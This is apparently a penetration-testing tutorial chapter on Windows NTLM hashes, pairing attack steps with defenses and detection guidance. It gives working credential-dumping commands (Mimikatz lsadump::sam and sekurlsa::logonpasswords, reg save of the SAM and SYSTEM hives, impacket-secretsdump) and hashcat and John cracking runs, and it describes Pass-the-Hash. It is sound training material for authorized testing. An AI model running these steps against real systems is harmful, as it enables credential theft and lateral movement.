# Windows NTLM Hash Extraction and Cracking

## 1. Understanding NTLM

NTLM is a Windows authentication protocol. Several related concepts are important during credential assessments, but they should not be confused.

| Term | Description |
|---|---|
| LM hash | Legacy password hash using a weak DES-based construction |
| NT hash (often called NTLM hash) | A password-derived hash calculated using MD4 |
| Net-NTLMv1 | A challenge-response authentication mechanism |
| Net-NTLMv2 | A stronger challenge-response authentication mechanism |
| SAM | Local Windows account database containing account information and password hashes |
| LSASS | Windows process responsible for local security and authentication functions; it can contain credential material in memory |
| NTDS.dit | Active Directory database containing domain account information, including password-related data |

### 1.1 How the NT Hash Works

The NT hash is calculated using the MD4 algorithm on the password encoded as UTF-16LE.

Conceptually:

```text
NT Hash = MD4(UTF-16LE(password))
```

NT hashes are not salted.

This means that identical passwords produce identical NT hashes, even when they belong to different local accounts or computers.

This has important security implications:
- Password reuse can be identified through matching hashes.
- Captured NT hashes can be valuable credential material.
- Weak passwords can be recovered through offline dictionary and rule-based attacks.
- NT hashes can potentially be abused for Pass-the-Hash authentication.

**Important distinction:** Pass-the-Hash uses an NT hash as authentication material. It is not the same as capturing and cracking a Net-NTLMv2 challenge-response exchange.

### 1.2 SAM vs. LSASS vs. NTDS.dit

| Component | Purpose | Assessment relevance |
|---|---|---|
| SAM | Stores local Windows account information and password hashes | Local account hash extraction |
| LSASS | Handles security-related authentication operations and maintains credential material in memory | In-memory credential assessment |
| NTDS.dit | Stores Active Directory domain database information | Domain account credential assessment |

The SAM database is normally located at:

```text
C:\Windows\System32\config\SAM
```

LSASS runs as:

```text
C:\Windows\System32\lsass.exe
```

The Active Directory database is normally located at:

```text
C:\Windows\NTDS\NTDS.dit
```

This chapter focuses on local Windows account hashes and LSASS credential exposure. Domain database extraction is a separate assessment area.

---

## 2. Local Account Enumeration

Before attempting any credential assessment, identify the local accounts, groups, and privileges available to the current user.

### 2.1 Enumerate Local Users

Run from PowerShell:

```powershell
Get-LocalUser
```

Display account names and enabled status:

```powershell
Get-LocalUser | Select-Object Name, Enabled, LastLogon
```

Alternative using the Windows command line:

```cmd
net user
```

Display information about a particular account:

```cmd
net user administrator
```

### 2.2 Enumerate Local Groups

```powershell
Get-LocalGroup
```

List members of the local Administrators group:

```powershell
Get-LocalGroupMember -Group "Administrators"
```

Alternative:

```cmd
net localgroup administrators
```

### 2.3 Identify the Current User and Privileges

```cmd
whoami
whoami /groups
whoami /priv
```

Check the current account's security context:

```powershell
whoami /all
```

These commands help establish whether the current user has administrative privileges or relevant security privileges.

### 2.4 Check the Operating System

```powershell
Get-ComputerInfo | Select-Object WindowsProductName, WindowsVersion, OsBuildNumber
```

This is useful when documenting the Windows version and identifying which security protections may be available.

---

## 3. Mimikatz — Authorized Lab Assessment

Mimikatz is a Windows security research tool that can interact with Windows authentication components and retrieve credential material.

It is commonly used in controlled penetration-testing labs to demonstrate:
- Local SAM hash extraction.
- LSASS credential exposure.
- Authentication weaknesses.
- The effectiveness of Windows credential protections.

**Only perform these operations in an isolated lab or on systems where explicit authorization has been granted.**

### 3.1 Start Mimikatz

From an elevated PowerShell session in an authorized lab:

```powershell
.\mimikatz.exe
```

### 3.2 Check Debug Privileges

Inside Mimikatz:

```text
privilege::debug
```

This attempts to enable the SeDebugPrivilege privilege.

It generally requires an elevated security context and may fail if the account does not have the required permissions.

### 3.3 Elevate the Token

```text
token::elevate
```

This attempts to impersonate an available SYSTEM token.

Successful execution depends on the available privileges and security context.

### 3.4 Extract Local SAM Hashes

```text
lsadump::sam
```

This command attempts to retrieve local account password hashes from the SAM database.

Full SAM access generally requires SYSTEM-level privileges.

The output can include:
- Account names.
- Relative identifiers (RIDs).
- LM hashes, where present.
- NT hashes.

### 3.5 Assess LSASS Credential Exposure

```text
sekurlsa::logonpasswords
```

This command attempts to retrieve credential material from LSASS memory.

Depending on the Windows configuration and available authentication material, the output may contain:
- Usernames.
- Domain names.
- NTLM hashes.
- Kerberos-related material.
- Other authentication information.

Not every credential will be available in plaintext or recoverable form.

### 3.6 Understand Common Failures

These commands may fail because of:
- Insufficient privileges.
- Windows Defender or third-party endpoint protection.
- Credential Guard.
- LSA Protection.
- Restricted access to LSASS.
- Windows security policy.

A failed extraction does not automatically prove that the environment is secure. Document the actual protection encountered and validate it independently.

---

## 4. Alternative SAM Extraction Using Registry Hives

In an authorized Windows lab, the SAM and SYSTEM registry hives can be exported for offline analysis.

The SYSTEM hive contains boot-key material required to decrypt information in the SAM database.

From an elevated command prompt:

```cmd
mkdir C:\Temp
reg save HKLM\SAM C:\Temp\SAM
reg save HKLM\SYSTEM C:\Temp\SYSTEM
```

The resulting files are:

```text
C:\Temp\SAM
C:\Temp\SYSTEM
```

Transfer the files securely to the authorized analysis machine and protect them as sensitive credential material.

### 4.1 Extract Hashes With Impacket

On Kali Linux, Impacket includes `secretsdump.py`.

Check whether it is installed:

```bash
which impacket-secretsdump
which secretsdump.py
```

Use the saved registry hives for offline extraction:

```bash
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
```

On installations that use the older command name:

```bash
secretsdump.py -sam SAM -system SYSTEM LOCAL
```

The output can include local account information and password hashes.

**Important:** The SAM and SYSTEM files are highly sensitive. Do not upload them to GitHub or include them in public portfolio repositories.

---

## 5. Preparing NTLM Hashes for Cracking

After extracting hashes, prepare a clean input file for Hashcat.

### 5.1 Create a Hash File

```bash
nano ntlm.hash
```

For a simple Hashcat input file, use one 32-character hexadecimal NT hash per line:

```text
<NT_HASH_1>
<NT_HASH_2>
```

Do not include usernames or other fields unless you are deliberately using a supported username-prefixed format.

### 5.2 Inspect the File

```bash
cat ntlm.hash
```

Check the file's contents and number of entries:

```bash
wc -l ntlm.hash
```

### 5.3 Understand PWDump-Style Output

Some extraction tools produce colon-separated output similar to:

```text
username:RID:LM_HASH:NT_HASH:::
```

The NT hash is the fourth field.

For a PWDump-style file, the NT hash can be extracted with:

```bash
cut -d ':' -f 4 pwdump.txt > ntlm.hash
```

This example assumes every input line follows that exact format. Verify the resulting file before using it.

### 5.4 Verify Hash Format

An NT hash is normally represented by 32 hexadecimal characters.

You can check the format with:

```bash
awk 'length($0) != 32 || $0 !~ /^[0-9a-fA-F]+$/ {print "Check:", $0}' ntlm.hash
```

If the command prints entries, inspect and correct the file before continuing.

---

## 6. Cracking NTLM Hashes With Hashcat

Hashcat supports NTLM password hashes.

The Hashcat mode for NTLM is:

<badge color="success">Mode 1000</badge>

Confirm the available mode:

```bash
hashcat --help | grep -i ntlm
```

### 6.1 Dictionary Attack

Use `rockyou.txt` as the initial wordlist:

```bash
hashcat -m 1000 -a 0 ntlm.hash /usr/share/wordlists/rockyou.txt
```

Explanation:

| Argument | Purpose |
|---|---|
| `-m 1000` | NTLM hash mode |
| `-a 0` | Straight/dictionary attack |
| `ntlm.hash` | Input hash file |
| `rockyou.txt` | Wordlist |

### 6.2 Rule-Based Dictionary Attack

If the basic dictionary attack does not recover the password, apply a rule set:

```bash
hashcat -m 1000 -a 0 ntlm.hash \
/usr/share/wordlists/rockyou.txt \
-r /usr/share/hashcat/rules/best64.rule
```

A rule set modifies each wordlist entry to generate additional password candidates.

For more information, see the chapter:

`03-wordlist-mutation-and-rules.md`

### 6.3 Use a Custom Rule File

```bash
hashcat -m 1000 -a 0 ntlm.hash \
/usr/share/wordlists/rockyou.txt \
-r custom.rule
```

### 6.4 Display Recovered Passwords

```bash
hashcat -m 1000 ntlm.hash --show
```

This displays recovered results stored in Hashcat's potfile.

### 6.5 Display Hashes That Remain Unrecovered

```bash
hashcat -m 1000 ntlm.hash --left
```

This displays hashes that have not yet been recovered.

### 6.6 Monitor the Cracking Session

```bash
hashcat -m 1000 ntlm.hash \
/usr/share/wordlists/rockyou.txt \
--status --status-timer=10
```

The status options provide periodic information about the running session.

### 6.7 Use John the Ripper as an Alternative

John the Ripper also supports NTLM hashes.

Check the available format:

```bash
john --list=formats | grep -i NT
```

Run a dictionary attack:

```bash
john --format=NT \
--wordlist=/usr/share/wordlists/rockyou.txt \
ntlm.hash
```

Apply John rules:

```bash
john --format=NT \
--wordlist=/usr/share/wordlists/rockyou.txt \
--rules \
ntlm.hash
```

Display recovered results:

```bash
john --show --format=NT ntlm.hash
```

---

## 7. Understanding Pass-the-Hash

Pass-the-Hash (PtH) is an authentication technique that abuses an NT hash instead of requiring the original plaintext password.

In certain Windows authentication scenarios, an attacker who obtains a valid NT hash can use it as authentication material without first recovering the original password.

This creates a serious risk when:
- Local administrator passwords are reused across machines.
- Privileged accounts authenticate to untrusted endpoints.
- NTLM authentication is unnecessarily enabled.
- Credential material is exposed through SAM or LSASS.
- Administrative access is not sufficiently segmented.

**Important:** Pass-the-Hash is covered in the next chapter. It is a different technique from offline password cracking.

---

## 8. Security Protections and Defensive Controls

Windows provides several protections designed to reduce credential exposure.

### 8.1 Credential Guard

Credential Guard uses virtualization-based security to isolate and protect sensitive authentication material.

Microsoft documentation:

https://learn.microsoft.com/en-us/windows/security/identity-protection/credential-guard/

### 8.2 LSA Protection

LSA Protection restricts which processes and signed code can interact with the Local Security Authority.

It helps prevent unauthorized code from accessing sensitive authentication processes.

Microsoft documentation:

https://learn.microsoft.com/en-us/windows/security/identity-protection/lsa-protection

### 8.3 Additional Defensive Recommendations

- Use unique, strong local administrator passwords.
- Deploy Windows LAPS to manage local administrator passwords.
- Enable Credential Guard on supported systems.
- Enable LSA Protection.
- Restrict administrative privileges.
- Apply Microsoft's recommended Attack Surface Reduction rules.
- Monitor suspicious access to LSASS.
- Restrict and reduce NTLM authentication where operationally possible.
- Avoid reusing privileged credentials across endpoints.
- Use separate administrative accounts and privileged access workstations.
- Review endpoint protection alerts for credential-dumping activity.

### 8.4 Windows LAPS

Windows Local Administrator Password Solution (Windows LAPS) automatically manages and backs up local administrator passwords.

This helps prevent the same local administrator password from being reused across multiple computers.

Documentation:

https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview

---

## 9. Detection and Monitoring

Credential dumping should be monitored through endpoint telemetry, Windows security logs, and EDR solutions.

### 9.1 Important Detection Indicators

Potential indicators include:

- Unexpected processes attempting to access LSASS.
- Unusual access to the SAM registry hive.
- Suspicious use of credential extraction utilities.
- Unexpected creation of memory dump files.
- Abnormal access to sensitive registry locations.
- Attempts to obtain elevated privileges before credential extraction.

### 9.2 Sysmon Monitoring

Sysmon can help detect suspicious process access and file creation.

Useful event IDs include:

| Event ID | Description |
|---|---|
| 1 | Process creation |
| 10 | Process access |
| 11 | File creation |
| 13 | Registry value modification |

Event ID 10 is particularly useful when investigating unexpected access to `lsass.exe`.

### 9.3 Windows Security Logs

Review relevant security events, including:

| Event ID | Description |
|---|---|
| 4672 | Special privileges assigned to a new logon |
| 4688 | Process creation, when process creation auditing is enabled |
| 4656 | Handle requested for an object, when the relevant auditing is configured |

These events provide investigative context. They do not independently prove that credential dumping occurred.

### 9.4 MITRE ATT&CK Mapping

| Technique | ID | Description |
|---|---|---|
| OS Credential Dumping | T1003 | Credential extraction from operating system components |
| LSASS Memory | T1003.001 | Credential material obtained from LSASS |
| Security Account Manager | T1003.002 | Extraction from the SAM database |
| NTDS | T1003.003 | Extraction from Active Directory's NTDS database |
| Pass the Hash | T1550.002 | Authentication using an existing NTLM hash |

References:

- https://attack.mitre.org/techniques/T1003/
- https://attack.mitre.org/techniques/T1003/001/
- https://attack.mitre.org/techniques/T1003/002/
- https://attack.mitre.org/techniques/T1550/002/

---

## 10. Key Takeaways

- SAM stores local Windows account information and password hashes.
- LSASS may contain sensitive credential material in process memory.
- NTDS.dit stores Active Directory domain account information.
- NT hashes use MD4 and are not salted.
- Identical passwords produce identical NT hashes.
- Mimikatz can assess local SAM hashes and LSASS credential exposure in authorized labs.
- Registry hive extraction provides an alternative offline assessment workflow.
- Impacket's `secretsdump` can process authorized SAM and SYSTEM hive copies.
- Hashcat mode `1000` is used for NTLM hashes.
- John the Ripper provides an alternative for offline NTLM password assessment.
- Pass-the-Hash and Net-NTLMv2 are distinct from ordinary offline NTLM hash cracking.
- Credential Guard and LSA Protection help reduce credential exposure.
- Findings should consider password reuse, privilege level, lateral movement potential, and endpoint protections.

---

## 11. Tools Reference

| Tool | Purpose | Link |
|---|---|---|
| Mimikatz | Windows credential assessment | [GitHub](https://github.com/gentilkiwi/mimikatz) |
| Hashcat | Offline password recovery | [Official website](https://hashcat.net/hashcat/) |
| John the Ripper | Password auditing | [GitHub](https://github.com/openwall/john) |
| Impacket | Windows network protocol and credential assessment utilities | [GitHub](https://github.com/fortra/impacket) |
| Sysmon | Windows system monitoring | [Microsoft Sysinternals](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) |
| Windows LAPS | Local administrator password management | [Microsoft documentation](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview) |

## 12. References

- [Microsoft — Passwords Technical Overview](https://learn.microsoft.com/en-us/windows-server/security/kerberos/passwords-technical-overview)
- [Microsoft — Credential Guard](https://learn.microsoft.com/en-us/windows/security/identity-protection/credential-guard/)
- [Microsoft — LSA Protection](https://learn.microsoft.com/en-us/windows/security/identity-protection/lsa-protection)
- [Microsoft — Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- [Hashcat — Example Hashes](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [MITRE ATT&CK — OS Credential Dumping (T1003)](https://attack.mitre.org/techniques/T1003/)
- [MITRE ATT&CK — LSASS Memory (T1003.001)](https://attack.mitre.org/techniques/T1003/001/)
- [MITRE ATT&CK — SAM (T1003.002)](https://attack.mitre.org/techniques/T1003/002/)
- [MITRE ATT&CK — Pass the Hash (T1550.002)](https://attack.mitre.org/techniques/T1550/002/)

---

**Disclaimer:** This material is intended for authorized penetration testing, security research, and controlled lab environments only. Never extract, retain, or publish credentials from systems without explicit authorization.
